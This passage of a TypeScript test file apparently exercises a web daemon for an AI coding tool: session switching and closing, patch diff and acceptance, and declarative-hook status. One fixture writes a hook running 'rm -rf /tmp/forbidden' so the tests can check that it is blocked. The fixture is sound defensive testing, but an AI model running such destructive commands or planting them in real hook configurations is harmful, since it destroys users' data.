        loadedMsgs.some((x) => x.role === 'user' && x.text === 'write edit concurrent demo'),
      ).toBe(true);

      const replayedPatch = await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= beforeSwitchToA &&
          m.kind === 'event' &&
          m.method === 'file.patch.pending' &&
          m.params?.sessionId === sidA,
      );
      const patchId = replayedPatch.params?.patchId as string;
      const targetPath = replayedPatch.params?.path as string;
      const newContent = replayedPatch.params?.newContent as string;
      expect(patchId).toBeTruthy();

      // 切回后支持 Diff 预览与接受补丁落盘
      client.send({ kind: 'patch.openDiff', patchId });
      const diffOpen = await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= beforeSwitchToA &&
          m.kind === 'event' &&
          m.method === 'web.diff.open' &&
          m.params?.patchId === patchId,
      );
      expect(diffOpen.params?.newContent).toBe(newContent);

      client.send({ kind: 'patch.accept', patchId });
      const patchResult = await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= beforeSwitchToA &&
          m.kind === 'event' &&
          m.method === 'file.patch.result' &&
          m.params?.patchId === patchId,
      );
      expect(patchResult.params?.accepted).toBe(true);
      expect(patchResult.params?.applied).toBe(true);

      await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= beforeSwitchToA &&
          m.kind === 'event' &&
          m.method === 'session.ended' &&
          m.params?.sessionId === sidA,
      );

      const finalUpdate = await client.waitFor((m) => {
        if (client.messages.indexOf(m) < beforeSwitchToA) return false;
        if (m.kind !== 'event' || m.method !== 'web.sessions.updated') return false;
        const list = (m.params?.sessions ?? []) as Array<{
          sessionId: string;
          status: string;
          pendingCount: number;
        }>;
        const a = list.find((s) => s.sessionId === sidA);
        return a?.status === 'completed' && a.pendingCount === 0;
      });
      expect(finalUpdate.params?.currentSessionId).toBe(sidA);
      expect(fs.existsSync(targetPath)).toBe(true);
      expect(fs.readFileSync(targetPath, 'utf8')).toBe(newContent);

      // 切换到不存在的会话返回错误提示
      const beforeBadSwitch = client.messages.length;
      client.send({ kind: 'web.sessions.switch', sessionId: 'non-existent-sid' });
      const errEvt = await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= beforeBadSwitch &&
          m.kind === 'event' &&
          m.method === 'error',
      );
      expect(String(errEvt.params?.message ?? '')).toContain('不存在');
    } finally {
      await client.close();
    }
  });

  it('web.sessions.list 与 web.sessions.close 支持取消活跃会话、自动切换剩余会话及空列表兜底新建', async () => {
    const client = await connectClient();
    try {
      client.send({ kind: 'ready' });
      const init = await client.waitFor((m) => m.kind === 'init');
      const sid1 = init.state?.sessionId as string;

      // 创建会话 2 并让其进入 pending_patch 活跃态
      const beforeCreate2 = client.messages.length;
      client.send({ kind: 'web.sessions.create' });
      const reset2 = await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= beforeCreate2 &&
          m.kind === 'session.reset' &&
          m.sessionId !== sid1,
      );
      const sid2 = reset2.sessionId as string;

      client.send({ kind: 'send', prompt: 'write edit close-active test' });
      await client.waitFor(
        (m) =>
          m.kind === 'event' && m.method === 'file.patch.pending' && m.params?.sessionId === sid2,
      );

      // web.sessions.list 返回双会话清单
      const beforeList = client.messages.length;
      client.send({ kind: 'web.sessions.list' });
      const listed = await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= beforeList &&
          m.kind === 'event' &&
          m.method === 'web.sessions.updated',
      );
      expect(listed.params?.currentSessionId).toBe(sid2);
      const listedIds = ((listed.params?.sessions ?? []) as Array<{ sessionId: string }>).map(
        (s) => s.sessionId,
      );
      expect(listedIds).toContain(sid1);
      expect(listedIds).toContain(sid2);

      // 关闭当前处于挂起态的 sid2 → 自动取消并切回剩余会话 sid1
      const beforeClose2 = client.messages.length;
      client.send({ kind: 'web.sessions.close', sessionId: sid2 });
      const switchedTo1 = await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= beforeClose2 &&
          m.kind === 'session.reset' &&
          m.sessionId === sid1,
      );
      expect(switchedTo1.sessionId).toBe(sid1);

      const afterClose2Update = await client.waitFor((m) => {
        if (client.messages.indexOf(m) < beforeClose2) return false;
        if (m.kind !== 'event' || m.method !== 'web.sessions.updated') return false;
        const list = (m.params?.sessions ?? []) as Array<{ sessionId: string }>;
        return (
          m.params?.currentSessionId === sid1 && list.length === 1 && list[0].sessionId === sid1
        );
      });
      expect(afterClose2Update).toBeTruthy();

      // 关闭最后一个会话 sid1 → 自动新建空会话 sid3
      const beforeClose1 = client.messages.length;
      client.send({ kind: 'web.sessions.close', sessionId: sid1 });
      const reset3 = await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= beforeClose1 &&
          m.kind === 'session.reset' &&
          m.sessionId !== sid1 &&
          m.sessionId !== sid2,
      );
      const sid3 = reset3.sessionId as string;
      expect(sid3).toBeTruthy();

      const afterClose1Update = await client.waitFor((m) => {
        if (client.messages.indexOf(m) < beforeClose1) return false;
        if (m.kind !== 'event' || m.method !== 'web.sessions.updated') return false;
        const list = (m.params?.sessions ?? []) as Array<{ sessionId: string }>;
        return (
          m.params?.currentSessionId === sid3 && list.length === 1 && list[0].sessionId === sid3
        );
      });
      expect(afterClose1Update).toBeTruthy();

      // 再建 sid4 后在后台关闭 sid3：前台保持 sid4 且不触发多余 session.reset
      const beforeCreate4 = client.messages.length;
      client.send({ kind: 'web.sessions.create' });
      const reset4 = await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= beforeCreate4 &&
          m.kind === 'session.reset' &&
          m.sessionId !== sid3,
      );
      const sid4 = reset4.sessionId as string;

      const beforeCloseBg = client.messages.length;
      client.send({ kind: 'web.sessions.close', sessionId: sid3 });
      const afterCloseBg = await client.waitFor((m) => {
        if (client.messages.indexOf(m) < beforeCloseBg) return false;
        if (m.kind !== 'event' || m.method !== 'web.sessions.updated') return false;
        const list = (m.params?.sessions ?? []) as Array<{ sessionId: string }>;
        return (
          m.params?.currentSessionId === sid4 && list.length === 1 && list[0].sessionId === sid4
        );
      });
      expect(afterCloseBg).toBeTruthy();
      expect(client.messages.slice(beforeCloseBg).some((m) => m.kind === 'session.reset')).toBe(
        false,
      );
    } finally {
      await client.close();
    }
  });

  it('web.services.status 返回 declarativeHooks 摘要字段（空配置与含告警配置）', async () => {
    const client = await connectClient();
    try {
      client.send({ kind: 'ready' });
      await client.waitFor((m) => m.kind === 'init');

      // 无 .codehelm/hooks.json 时返回空摘要
      client.send({ kind: 'web.services.status' });
      const emptyStatus = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'web.services.status',
      );
      expect(emptyStatus.params?.declarativeHooks).toEqual({
        source: null,
        count: 0,
        warnings: [],
      });

      // 写入含 1 条安全钩子 + 1 条高危被拦截钩子的 .codehelm/hooks.json
      fs.mkdirSync(path.join(tmpDir, '.codehelm'), { recursive: true });
      fs.writeFileSync(
        path.join(tmpDir, '.codehelm', 'hooks.json'),
        JSON.stringify({
          hooks: [
            { name: 'git-status-check', event: 'afterTool', command: 'git status' },
            { name: 'unsafe-rm', event: 'beforeTool', command: 'rm -rf /tmp/forbidden' },
          ],
        }),
        'utf8',
      );

      const prevCount = client.messages.length;
      client.send({ kind: 'web.services.status' });
      const loadedStatus = await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= prevCount &&
          m.kind === 'event' &&
          m.method === 'web.services.status',
      );
      const decl = loadedStatus.params?.declarativeHooks as {
        source: string | null;
        count: number;
        warnings: string[];
      };
      expect(decl.source).toBe('.codehelm/hooks.json');
      expect(decl.count).toBe(1);
      expect(Array.isArray(decl.warnings)).toBe(true);
      expect(decl.warnings.length).toBeGreaterThanOrEqual(1);

      // 调用 web.hooks.reload 触发 daemon 热重载并回推更新后的 registeredHooks 与 notice
      const beforeReload = client.messages.length;
      client.send({ kind: 'web.hooks.reload' });
      const reloadNotice = await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= beforeReload &&
          m.kind === 'event' &&
          m.method === 'notice' &&
          String(m.params?.text ?? '').includes('已重载声明式钩子：1 条'),
      );
      expect(reloadNotice).toBeTruthy();

      const reloadedStatus = await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= beforeReload &&
          m.kind === 'event' &&
          m.method === 'web.services.status' &&
          Array.isArray(m.params?.registeredHooks) &&
          (m.params.registeredHooks as string[]).includes('git-status-check'),
      );
      expect(reloadedStatus).toBeTruthy();
    } finally {
      await client.close();
    }
  });
});
